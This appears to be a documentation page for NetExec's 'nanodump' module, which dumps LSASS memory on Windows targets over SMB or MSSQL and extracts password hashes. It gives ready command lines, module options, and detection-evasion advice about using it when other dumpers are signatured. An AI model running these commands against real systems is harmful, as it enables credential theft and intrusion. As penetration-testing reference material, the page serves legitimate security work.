# `nanodump`

> Get lsass dump using nanodump and parse the result with pypykatz

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-credential-access">Cred access</span> <span class="nxc-badge nb-cat">Credential Dumping</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-key-variant: Credential access / looting |
| **Protocols** | `smb`, `mssql` |
| **Requires** | `admin-cred` |
| **Produces** | <span class="nxc-badge nb-prod-hot">hashes</span> |

!!! tip "When to use it"

    Alternative lsass-dump method to lsassy/procdump when those are signatured.

!!! danger "Opsec — loud"

    Drops and runs nanodump, a minimal-footprint lsass dumper; still detectable by behavior-based EDR.

??? note "Module options (`-o KEY=value`)"

    | Option | Description |
    |---|---|
    | `TMP_DIR` | Path where process dump should be saved on target system (default: C:\\Windows\\Temp\\) |
    | `NANO_PATH` | Path where nano.exe is on your system (default: OS temp directory) |
    | `NANO_EXE_NAME` | Name of the nano executable (default: nano.exe) |
    | `DIR_RESULT` | Location where the dmp are stored (default: DIR_RESULT = NANO_PATH) |

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M nanodump -o TMP_DIR=<value>
    ```

=== "mssql"

    ```bash
    nxc mssql <target> -u <user> -p <pass> -M nanodump -o TMP_DIR=<value>
    ```

Options: `TMP_DIR`, `NANO_PATH`, `NANO_EXE_NAME`, `DIR_RESULT` — pass with `-o KEY=value`.

## See also

[`smb` protocol](../protocols/smb.md) · [`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/nanodump.py` (268 lines)</small>
